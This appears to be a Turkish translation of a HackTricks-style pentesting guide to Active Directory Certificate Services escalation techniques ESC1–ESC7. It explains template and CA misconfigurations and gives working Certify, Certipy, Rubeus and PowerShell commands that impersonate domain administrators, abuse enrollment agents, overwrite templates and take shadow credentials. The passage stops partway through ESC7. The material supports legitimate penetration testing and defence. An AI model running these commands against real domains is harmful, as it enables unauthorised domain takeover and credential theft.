# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD CS Etki Alanı Yetki Yükseltme

{{#include ../../../banners/hacktricks-training.md}}


**Bu, gönderilerin yetki yükseltme tekniği bölümlerinin bir özetidir:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Hatalı Yapılandırılmış Sertifika Şablonları - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Açıklama

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Hatalı Yapılandırılmış Sertifika Şablonları - ESC1 Açıklaması

- **Kurumsal CA, düşük ayrıcalıklı kullanıcılara kayıt hakları verir.**
- **Yönetici onayı gerekmez.**
- **Yetkili personelin imzaları gerekmez.**
- **Sertifika şablonlarındaki güvenlik tanımlayıcıları aşırı izin verici yapılandırılmıştır ve düşük ayrıcalıklı kullanıcıların kayıt hakkı elde etmesine olanak tanır.**
- **Sertifika şablonları, kimlik doğrulamayı kolaylaştıran EKU'ları tanımlayacak şekilde yapılandırılmıştır:**
  - İstemci Kimlik Doğrulaması (OID 1.3.6.1.5.5.7.3.2), PKINIT İstemci Kimlik Doğrulaması (1.3.6.1.5.2.3.4), Akıllı Kart Oturumu Açma (OID 1.3.6.1.4.1.311.20.2.2), Herhangi Bir Amaç (OID 2.5.29.37.0) gibi Genişletilmiş Anahtar Kullanımı (EKU) tanımlayıcıları veya EKU bulunmaması (SubCA) bu kapsamdadır.
- **Şablon, istekte bulunanların Sertifika İmzalama İsteğine (CSR) bir subjectAltName eklemesine izin verir:**
  - Active Directory (AD), mevcutsa kimlik doğrulaması için sertifikadaki subjectAltName'i (SAN) önceliklendirir. Bu, CSR'de SAN belirtilerek herhangi bir kullanıcının (ör. etki alanı yöneticisinin) kimliğine bürünmek üzere sertifika istenebileceği anlamına gelir. SAN'ın istekte bulunan tarafından belirtilip belirtilemeyeceği, sertifika şablonunun AD nesnesindeki `mspki-certificate-name-flag` özelliğiyle gösterilir. Bu özellik bir bit maskesidir; `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağının bulunması, istekte bulunanın SAN belirtmesine izin verir.

> [!CAUTION]
> Bu ayarlar, tamamlanmış bir kimliğe bürünme yolunu değil, ESC1 şablonu adayını belirler. Hedef sorumlunun şablonu yayımlayan bir CA'da kayıt yaptırabildiğini, CA kaydına izin verildiğini ve verilen sertifikanın kimlik doğrulama uç noktasının güçlü SID eşleme kurallarını karşıladığını kontrol edin. Güncel yamalara sahip KDC'ler, sertifikanın SID'si hedefle eşleşmiyorsa istenen UPN'yi reddedebilir; bkz. [Microsoft'un sertifika eşleme kılavuzu](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

**Etki Alanı Bilgisayarları** grubuna verilen kayıt hakları, asıl kullanıcı kayıt yaptıramasa bile hazırlık aşamasındaki bir bilgisayar kimliğini uygun hâle getirebilir. Bilgisayar sorumlusunun haklarını ayrıca değerlendirin. İstek göndermeden önce `msPKI-Minimal-Key-Size` değerini kontrol edin: 4096 bit RSA anahtarı gerektiren bir şablon, istemcinin varsayılan 2048 bit anahtarını reddeder. İstekte belirtilen bir hedef SID, SID uyuşmazlığını ancak CA ve KDC ortaya çıkan sertifikayı ve eşlemeyi kabul ederse giderebilir; ne şablon bayrakları ne de tek başına bir Enroll ACE bunu kanıtlar.

Bu özellik bazen ürünlerin veya dağıtım hizmetlerinin anında HTTPS ya da ana bilgisayar sertifikaları oluşturmasını desteklemek için veya konuya dair bilgi eksikliği nedeniyle etkinleştirilir.

Bu seçeneğin kullanılmasıyla sertifika oluşturmanın bir uyarıyı tetiklediği belirtiliyor; mevcut bir sertifika şablonu (örneğin `WebServer` şablonu, `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` etkin olan) kopyalanıp kimlik doğrulama OID'si eklenecek şekilde değiştirildiğinde ise böyle bir durum söz konusu değildir.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Kötüye Kullanım

**Güvenlik açığı bulunan sertifika şablonlarını bulmak** için şunu çalıştırabilirsiniz:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

**Bu güvenlik açığını kötüye kullanarak yönetici kimliğine bürünmek** için şu komut çalıştırılabilir:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Ardından oluşturulan **sertifikayı `.pfx`** biçimine dönüştürebilir ve **Rubeus veya certipy kullanarak yeniden kimlik doğrulaması yapmak** için kullanabilirsiniz:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

PFX oluşturmak için Windows ikili dosyaları "Certreq.exe" ve "Certutil.exe" kullanılabilir: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

AD Ormanı'nın yapılandırma şemasındaki sertifika şablonlarını; özellikle onay veya imza gerektirmeyen, İstemci Kimlik Doğrulaması ya da Akıllı Kart Oturumu Açma EKU'suna sahip olan ve `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağı etkin olanları, aşağıdaki LDAP sorgusunu çalıştırarak sıralayabilirsiniz:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Yanlış Yapılandırılmış Sertifika Şablonları - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Açıklama

İkinci kötüye kullanım senaryosu, ilk senaryonun bir çeşididir:

1. Kurumsal CA, düşük ayrıcalıklı kullanıcılara kayıt hakları verir.
2. Yönetici onayı gereksinimi devre dışı bırakılmıştır.
3. Yetkili imza gereksinimi kaldırılmıştır.
4. Sertifika şablonundaki aşırı izin verici bir güvenlik tanımlayıcısı, düşük ayrıcalıklı kullanıcılara sertifika kaydı hakları verir.
5. **Sertifika şablonu, Any Purpose EKU'yu veya hiç EKU olmamasını içerecek şekilde tanımlanmıştır.**

**Any Purpose EKU** , saldırganın istemci kimlik doğrulaması, sunucu kimlik doğrulaması, kod imzalama vb. **herhangi bir amaç** için sertifika edinmesine olanak tanır. Bu senaryodan yararlanmak için **ESC3'te kullanılan teknik** uygulanabilir.

**EKU'su olmayan** ve alt CA sertifikası işlevi gören sertifikalar **herhangi bir amaçla** kullanılabilir ve **yeni sertifikaları imzalamak için de kullanılabilir**. Bu nedenle saldırgan, bir alt CA sertifikasından yararlanarak yeni sertifikalarda istediği EKU'ları veya alanları belirtebilir.

Ancak alt CA'ya **`NTAuthCertificates`** nesnesi tarafından güvenilmiyorsa (varsayılan ayar budur), **etki alanı kimlik doğrulaması** için oluşturulan yeni sertifikalar çalışmaz. Bununla birlikte saldırgan, herhangi bir EKU'ya ve istenen sertifika değerlerine sahip **yeni sertifikalar** oluşturabilir. Bunlar çok çeşitli amaçlar için **kötüye kullanılabilir** (ör. kod imzalama, sunucu kimlik doğrulaması vb.) ve ağdaki SAML, AD FS veya IPSec gibi diğer uygulamalar üzerinde önemli sonuçlar doğurabilir.<sup>[[6]](#references)</sup>

AD Ormanı'nın yapılandırma şemasında bu senaryoya uyan şablonları sıralamak için aşağıdaki LDAP sorgusu çalıştırılabilir:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Yanlış Yapılandırılmış Kayıt Aracısı Şablonları - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Açıklama

Bu senaryo ilk ve ikinciye benzer, ancak **farklı bir EKU'yu** (Sertifika İstek Aracısı) ve **2 farklı şablonu** **kötüye kullanır** (dolayısıyla 2 gereksinim kümesi vardır),

Microsoft belgelerinde **Kayıt Aracısı** olarak bilinen **Sertifika İstek Aracısı EKU'su** (OID 1.3.6.1.4.1.311.20.2.1), bir sorumlunun başka bir kullanıcının **adına** **sertifika** **almasını** sağlar.

**“Kayıt aracısı”** böyle bir **şablona** kaydolur ve elde ettiği **sertifikayı, diğer kullanıcı adına bir CSR'yi birlikte imzalamak için kullanır**. Ardından **birlikte imzalanmış CSR'yi** CA'ya **gönderir** ve **“başkası adına kayıt olma”ya izin veren** bir **şablona** kaydolur, CA da **“diğer” kullanıcıya ait bir sertifika** ile yanıt verir.<sup>[[6]](#references)</sup>

**1. gereksinimler:**

- Kurumsal CA, düşük ayrıcalıklı kullanıcılara kayıt hakları verir.
- Yönetici onayı gereksinimi kaldırılmıştır.
- Yetkili imza gereksinimi yoktur.
- Sertifika şablonunun güvenlik tanımlayıcısı aşırı izin vericidir ve düşük ayrıcalıklı kullanıcılara kayıt hakları verir.
- Sertifika şablonu, diğer sorumlular adına başka sertifika şablonları için istekte bulunulmasını sağlayan Sertifika İstek Aracısı EKU'sunu içerir.

**2. gereksinimler:**

- Kurumsal CA, düşük ayrıcalıklı kullanıcılara kayıt hakları verir.
- Yönetici onayı atlanır.
- Sürüm 1 hedef şablonu, daha yeni ayrıntılı yayın ilkesi denetimleri olmadan bir kayıt aracısını kabul edebilir; sürüm 2 veya daha yenisi için şablonu yalnızca sürümüne bakarak elemek yerine uygulama ilkesi yayın gereksinimlerini ve yetkili imzaları değerlendirin.
- Sertifika şablonunda tanımlı bir EKU, etki alanı kimlik doğrulamasına izin verir.
- Kayıt aracılarına yönelik kısıtlamalar CA'de uygulanmaz.

Hedef şablon ayrıca seçilen CA tarafından yayımlanmış olmalı, hedef hesabın kayıt olmasına izin vermeli ve amaçlanan etki alanı kimlik doğrulama kullanımını desteklemelidir. Bu hesapta gerekli konu/SAN özniteliklerini kontrol edin; örneğin AD'den konu e-postası oluşturan bir şablon, gerekli `mail` değeri olmayan bir hesap için sertifika veremez. Yalnızca bir aracı sertifikasına sahip olmak, bu hedef şablon koşullarını karşılamaz.

### <span class="translation-source-anchor" id="abuse-1"></span>Kötüye Kullanım

Bu senaryoyu kötüye kullanmak için [**Certify**](https://github.com/GhostPack/Certify) veya [**Certipy**](https://github.com/ly4k/Certipy) kullanabilirsiniz:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Kurumsal CA'ler, **kayıt aracısı sertifikası** **edinebilen** **kullanıcıları** , **aracıların** kayıt olmasına izin verilen şablonları ve kayıt aracısının adına hareket edebileceği **hesapları** kısıtlayabilir. Bu, `certsrc.msc` **eklentisinin** açılması, **CA'ya sağ tıklanması**, **Özellikler'e tıklanması** ve ardından “Enrollment Agents” sekmesine **gidilmesiyle** gerçekleştirilir.

Ancak CA'lar için **varsayılan** ayarın “**Kayıt aracılarını kısıtlama**” olduğu belirtilmektedir. Yöneticiler kayıt aracılarına yönelik kısıtlamayı etkinleştirip “Kayıt aracılarını kısıtla” olarak ayarladığında bile, varsayılan yapılandırma son derece izin verici kalır. **Everyone** grubunun, herhangi biri olarak tüm şablonlara kayıt olmasına izin verir.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Certi-Bhai ile yalnızca Windows'ta çalışan PowerShell PoC'leri

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai), Certify veya Certipy olmadan ESC1 ve ESC2/ESC3'ü uygulamaya koyar. Betikleri, `X509Enrollment` COM API'siyle dışa aktarılabilir 2048 bitlik bir RSA anahtarı oluşturur, PKCS#10 isteği hazırlar, LDAP üzerinden ilk `pKIEnrollmentService`'i bulur ve isteği `CertificateAuthority.Request` üzerinden gönderir, yanıtı `Cert:\CurrentUser\My` konumuna yükler ve Base64 kodlu bir PFX dışa aktarır. ESC1 betiği, saldırganın seçtiği bir UPN SAN'ı ekler (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, değer `0xb`); ESC2/ESC3 betikleri ise ilk sertifikayı, başka biri adına bir PKCS#7 isteğini imzalamak için kullanır.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Betikler, Rubeus ile doğrudan kullanıma yönelik özel anahtarı da içeren **PFX**'in Base64 kodlamasını yazdırır. Bunu `[Convert]::ToBase64String($cert.RawData)` ile değiştirmeyin: `RawData` yalnızca genel sertifikayı kodlar ve PKINIT isteğini imzalayamaz.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Güvenlik Açığı Bulunan Sertifika Şablonu Erişim Denetimi - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Açıklama**

**Sertifika şablonları** üzerindeki **güvenlik tanımlayıcısı** , belirli **AD sorumlularının** şablon üzerindeki **izinlerini** tanımlar.

Bir **saldırgan** , bir **şablonu** **değiştirmek** ve **istismar edilebilir yanlış yapılandırmalardan** herhangi birini **oluşturmak** için gerekli **izinlere** sahipse, bunlar **önceki bölümlerde** açıklanmıştır; bu da ayrıcalık yükseltmeyi mümkün kılabilir.

Sertifika şablonları için geçerli olan önemli izinler şunlardır:<sup>[[6]](#references)</sup>

- **Owner:** Nesne üzerinde örtük denetim yetkisi verir ve tüm özniteliklerin değiştirilmesine olanak tanır.
- **FullControl:** Tüm öznitelikleri değiştirme olanağı da dahil olmak üzere nesne üzerinde tam yetki sağlar.
- **WriteOwner:** Nesnenin sahibini, saldırganın denetimindeki bir sorumlu olarak değiştirmeye izin verir.
- **WriteDacl:** Erişim denetimlerinin değiştirilmesine olanak tanır ve saldırgana FullControl verilmesini sağlayabilir.
- **WriteProperty:** Nesnenin tüm özelliklerinin düzenlenmesine izin verir.

Ayrıca `CN=Certificate Templates,CN=Public Key Services,CN=Services,...` kapsayıcısındaki DACL'yi inceleyin. [`pKICertificateTemplate` sınıfıyla](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c) sınırlandırılmış, uygun bir `CreateChild` ACE veya geniş kapsamlı tam denetim, yeni bir şablon nesnesi oluşturmak için aday bir izindir. [Microsoft'un belgelerinde](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) bu kapsayıcının söz konusu şablon nesnelerini barındırdığı belirtilir. Oluşturma işleminin mümkün olup olmadığına karar vermeden önce eşleşen deny ACE'leri ve devralma ayarlarını inceleyin. Oluşturulan bir şablon tek başına sertifika vermez: bir CA şablonu yayımlamalı, istekte bulunan sorumlu hesabın kayıt erişimi olmalı ve sertifika, kimlik doğrulama uç noktasında hedeflenen kimlikle eşleşmelidir.

### <span class="translation-source-anchor" id="abuse-2"></span>Kötüye Kullanım

Şablonlar ve diğer PKI nesneleri üzerinde düzenleme hakları olan sorumlu hesapları belirlemek için Certify ile numaralandırma yapın:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Önceki örneğe benzer bir ayrıcalık yükseltme örneği:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4, bir kullanıcının sertifika şablonu üzerinde yazma ayrıcalıklarına sahip olması durumudur. Örneğin bu durum, ESC1'e karşı savunmasız hâle getirmek için sertifika şablonunun yapılandırmasının üzerine yazılarak istismar edilebilir.

İstekte bulunanın konuyu belirtmesine zaten izin veren ancak yalnızca Sunucu Kimlik Doğrulaması kullanımına sahip bir şablon, tek başına kullanıcı oturum açma şablonu değildir. Şablon üzerinde etkili denetim haklarına sahip bir saldırgan, sertifika istemeden önce kimlik doğrulama EKU'larını veya uygulama ilkelerini değiştirebilir; [Microsoft, Akıllı Kartla Oturum Açma EKU'sunun oturum açma amacını belgeliyor](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Bir CA'nın değiştirilmiş şablonu yayımladığını, istekte bulunanın kayıt yapabildiğini, onay/imza gereksinimlerinin karşılandığını ve verilen sertifikanın hedeflenen hesapla eşleştiğini doğrulayın. Özellikle [Tam Zorlama modundaki yamalı etki alanı denetleyicileri](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers), güçlü eşleştirme olmadan sertifikaları reddeder; İsteğe hedef UPN'yi eklemek bu gereksinimi atlatmaz.

Yukarıdaki yolda görebildiğimiz üzere, bu ayrıcalıklara yalnızca `JOHNPC` sahip; ancak kullanıcımız `JOHN`, `JOHNPC` için yeni `AddKeyCredentialLink` kenarına sahip. Bu teknik sertifikalarla ilgili olduğundan, bu saldırıyı ben de uyguladım; bu saldırı [Gölge Kimlik Bilgileri](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab) olarak bilinir.<sup>[[8]](#references)</sup> İşte kurbanın NT karmasını almak için Certipy'nin `shadow auto` komutuna kısa bir bakış.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** , tek bir komutla sertifika şablonunun yapılandırmasının üzerine yazabilir. **Varsayılan olarak**, Certipy yapılandırmanın **üzerine yazar** ve onu **ESC1'e karşı savunmasız** hâle getirir. Yapılandırmayı daha sonra saldırımızın ardından **geri yüklemek** için kullanışlı olacak eski yapılandırmayı kaydetmek üzere **`-save-old` parametresini de belirtebiliriz**.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Savunmasız PKI Nesnesi Erişim Denetimi - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Açıklama

Sertifika şablonları ve sertifika yetkilisinin ötesinde çeşitli nesneleri içeren, ACL tabanlı ilişkilerden oluşan kapsamlı ağ, AD CS sisteminin tamamının güvenliğini etkileyebilir. Güvenliği önemli ölçüde etkileyebilen bu nesneler şunları içerir:

- S4U2Self veya S4U2Proxy gibi mekanizmalar aracılığıyla ele geçirilebilecek CA sunucusunun AD bilgisayar nesnesi.
- CA sunucusunun RPC/DCOM sunucusu.
- Belirli kapsayıcı yolundaki `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>` tüm alt AD nesneleri veya kapsayıcıları. Bu yol, Sertifika Şablonları kapsayıcısı, Sertifika Yetkilileri kapsayıcısı, NTAuthCertificates nesnesi ve Kayıt Hizmetleri Kapsayıcısı gibi kapsayıcı ve nesneleri içerir ancak bunlarla sınırlı değildir.

Düşük ayrıcalıklı bir saldırgan bu kritik bileşenlerden herhangi birinin kontrolünü ele geçirmeyi başarırsa PKI sisteminin güvenliği tehlikeye girebilir.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Açıklama

[**CQure Academy gönderisinde**](https://cqureacademy.com/blog/enhanced-key-usage) ele alınan konu, Microsoft'un açıkladığı üzere **`EDITF_ATTRIBUTESUBJECTALTNAME2`** bayrağının etkilerine de değiniyor. Bir Sertifika Yetkilisi'nde (CA) etkinleştirildiğinde bu yapılandırma, Active Directory®'den oluşturulanlar da dahil olmak üzere **herhangi bir isteğin** **alternatif konu adına** **kullanıcı tanımlı değerlerin** eklenmesine izin verir. Bunun sonucunda **bir saldırgan** , etki alanı **kimlik doğrulaması** için yapılandırılmış **herhangi bir şablon** üzerinden (standart Kullanıcı şablonu gibi **ayrıcalıksız** kullanıcıların kayıt olmasına izin verenler de dahil) sertifika alabilir. Böylece saldırgan, etki alanı yöneticisi veya etki alanındaki **başka herhangi bir etkin kimlik** olarak kimlik doğrulaması yapmasını sağlayan bir sertifika edinebilir.<sup>[[9]](#references)</sup>

**Not**: Sertifika İmzalama İsteği'ne (CSR) **alternatif adlar** eklemek için `certreq.exe` içindeki `-attrib "SAN:"` bağımsız değişkenini kullanma yaklaşımı (“Ad Değer Çiftleri” olarak anılır), ESC1'deki SAN'ları istismar etme stratejisinden **farklıdır** . Buradaki fark, hesap bilgilerinin bir uzantı yerine sertifika özniteliği içinde **nasıl kapsüllendiğidir**.

### <span class="translation-source-anchor" id="abuse-3"></span>Kötüye Kullanım

Ayarın etkin olup olmadığını doğrulamak için kuruluşlar `certutil.exe` ile aşağıdaki komutu kullanabilir:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Bu işlem, esasen **uzak kayıt defterine erişim** kullanır; bu nedenle alternatif bir yöntem şöyle olabilir:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

[**Certify**](https://github.com/GhostPack/Certify) ve [**Certipy**](https://github.com/ly4k/Certipy) gibi araçlar bu yanlış yapılandırmayı tespit edip istismar edebilir:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Bu ayarları değiştirmek için, etki alanı **yönetici** haklarına veya eşdeğer yetkilere sahip olunduğu varsayımıyla, herhangi bir iş istasyonundan şu komut çalıştırılabilir:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Ortamınızda bu yapılandırmayı devre dışı bırakmak için bayrak şu komutla kaldırılabilir:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Mayıs 2022 güvenlik güncelleştirmelerinin ardından yeni verilen **sertifikalar** , **istekte bulunanın `objectSid` özelliğini** içeren bir **güvenlik uzantısı** barındırır. ESC1'de bu SID, belirtilen SAN'dan türetilir. Ancak **ESC6** için SID, SAN'ı değil, **istekte bulunanın `objectSid` değerini** yansıtır.\
> ESC6'dan yararlanmak için sistemin, **SAN'a yeni güvenlik uzantısından daha fazla öncelik veren** ESC10'a (Zayıf Sertifika Eşlemeleri) karşı savunmasız olması gerekir.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Güvenlik Açığı Bulunan Sertifika Yetkilisi Erişim Denetimi - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Saldırı 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Açıklama

Sertifika yetkilisinin erişim denetimi, CA eylemlerini düzenleyen bir dizi izin aracılığıyla sağlanır. Bu izinleri görüntülemek için `certsrv.msc`'yi açın, bir CA'ya sağ tıklayın, Özellikler'i seçin ve Güvenlik sekmesine gidin. Ayrıca izinler, aşağıdaki gibi komutlar kullanılarak PSPKI modülüyle listelenebilir:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Bu, sırasıyla “CA yöneticisi” ve “Sertifika Yöneticisi” rollerine karşılık gelen temel izinler, yani **`ManageCA`** ve **`ManageCertificates`**, hakkında bilgi sağlar.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Kötüye Kullanım

Bir sertifika yetkilisinde **`ManageCA`** izinlerine sahip olmak, sorumlu öznenin PSPKI kullanarak ayarları uzaktan değiştirmesini sağlar. Buna, herhangi bir şablonda SAN belirtimine izin vermek için **`EDITF_ATTRIBUTESUBJECTALTNAME2`** bayrağını açıp kapatmak da dahildir; bu, etki alanı ayrıcalıklarını yükseltmenin kritik bir unsurudur.

Bu işlemi basitleştirmek için PSPKI’nin **Enable-PolicyModuleFlag** cmdlet’i kullanılabilir; böylece doğrudan grafik arayüzle etkileşime geçmeden değişiklik yapılabilir.

**`ManageCertificates`** izinlerine sahip olmak, bekleyen isteklerin onaylanmasını ve böylece “CA sertifika yöneticisi onayı” korumasının aşılmasını sağlar.

Bir sertifika istemek, onaylamak ve indirmek için **Certify** ve **PSPKI** modülleri birlikte kullanılabilir:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Saldırı 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Açıklama

> [!WARNING]
> **Önceki saldırıda** **`Manage CA`** izinleri, **ESC6 saldırısını** gerçekleştirmek için **EDITF_ATTRIBUTESUBJECTALTNAME2** bayrağını **etkinleştirmek** amacıyla kullanıldı, ancak CA hizmeti (`CertSvc`) yeniden başlatılana kadar bunun hiçbir etkisi olmaz. Bir kullanıcının `Manage CA` erişim hakkı olduğunda, **hizmeti yeniden başlatmasına** da izin verilir. Ancak bu, **kullanıcının hizmeti uzaktan yeniden başlatabileceği anlamına gelmez**. Ayrıca, Mayıs 2022 güvenlik güncelleştirmeleri nedeniyle, E**SC6 saldırısı çoğu güncelleme uygulanmış ortamda varsayılan olarak çalışmayabilir** .

Bu nedenle burada başka bir saldırı sunulmaktadır.

Perquisites:

- Yalnızca **`ManageCA` izni**
- **`Manage Certificates`** izni (**`ManageCA`** üzerinden verilebilir)
- Sertifika şablonu **`SubCA`** **etkinleştirilmiş** olmalıdır (**`ManageCA`** üzerinden etkinleştirilebilir)

Bu teknik, `Manage CA` _ve_ `Manage Certificates` erişim haklarına sahip kullanıcıların **başarısız sertifika isteklerini düzenleyebilmesine** dayanır. **`SubCA`** sertifika şablonu **ESC1’e karşı savunmasızdır**, ancak şablona yalnızca **yöneticiler** kaydolabilir. Dolayısıyla bir **kullanıcı** , **`SubCA`** şablonuna kaydolmak için **istekte** bulunabilir; istek **reddedilir** , ancak **daha sonra yönetici tarafından düzenlenir**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Kötüye Kullanım

Kullanıcınızı yeni bir görevli olarak ekleyerek **`Manage Certificates` erişim hakkını kendinize verebilirsiniz** .

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
